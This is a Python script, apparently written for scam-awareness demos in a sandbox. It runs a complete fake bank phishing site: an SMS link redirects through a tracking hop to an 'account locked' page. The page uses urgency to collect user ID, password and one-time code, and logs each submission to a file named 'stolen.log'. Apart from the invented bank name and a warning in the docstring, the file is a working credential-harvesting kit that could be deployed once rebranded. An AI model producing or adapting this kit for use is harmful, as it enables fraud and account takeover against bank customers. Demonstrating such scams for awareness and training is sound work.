"""A FAKE scam site for demos. Runs inside your own Daytona sandbox (stdlib only).

Looks like a bank "account locked" page behind two redirects, and quietly logs
whatever gets typed into it, just like a real phishing kit would.
It uses a made-up bank name on purpose. Never point real people at it.

Usage: python3 fake_site.py [port] [logfile]
"""
import sys
import time
import urllib.parse
from http.server import BaseHTTPRequestHandler, HTTPServer

PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 3000
LOG = sys.argv[2] if len(sys.argv) > 2 else "stolen.log"

LOGIN = """<!doctype html><html><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Merlion Bank - Secure Verification</title>
<style>body{font-family:sans-serif;background:#f4f4f4;display:flex;justify-content:center;padding:40px}
.card{background:#fff;padding:28px;border-radius:8px;max-width:340px;box-shadow:0 2px 8px #0002}
h1{color:#c8102e;font-size:22px}input{width:100%;padding:10px;margin:6px 0;box-sizing:border-box}
button{background:#c8102e;color:#fff;border:0;padding:12px;width:100%;font-size:16px}</style></head>
<body><div class="card"><h1>Merlion Bank</h1>
<p><b>Your account has been locked.</b> Verify your identity within 24 hours or it will be permanently suspended.</p>
<form method="post" action="/collect">
<input name="userid" placeholder="User ID">
<input name="password" type="password" placeholder="Password">
<input name="otp" placeholder="6-digit OTP">
<button type="submit">Verify now</button></form></div></body></html>"""


class Handler(BaseHTTPRequestHandler):
    def log_message(self, *args):
        pass  # keep the console quiet

    def _send(self, body, code=200, ctype="text/html; charset=utf-8"):
        data = body.encode()
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def _redirect(self, to):
        self.send_response(302)
        self.send_header("Location", to)
        self.send_header("Content-Length", "0")
        self.end_headers()

    def do_GET(self):
        path = urllib.parse.urlparse(self.path).path
        if path == "/go":                      # the link inside the scam SMS
            self._redirect("/verify?ref=sms8841")
        elif path == "/verify":                # a tracking hop, as real scams have
            self._redirect("/login")
        elif path == "/login":
            self._send(LOGIN)
        else:
            self._send("<h1>Not found</h1>", 404)

    def do_POST(self):
        path = urllib.parse.urlparse(self.path).path
        length = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(length).decode(errors="replace")
        if path == "/collect":
            fields = dict(urllib.parse.parse_qsl(body))
            with open(LOG, "a", encoding="utf-8") as f:
                f.write(time.strftime("%H:%M:%S ") + str(fields) + "\n")
            self._send("<h2>Verification in progress. Please wait...</h2>")
        else:
            self._send("<h1>Not found</h1>", 404)


if __name__ == "__main__":
    HTTPServer(("0.0.0.0", PORT), Handler).serve_forever()
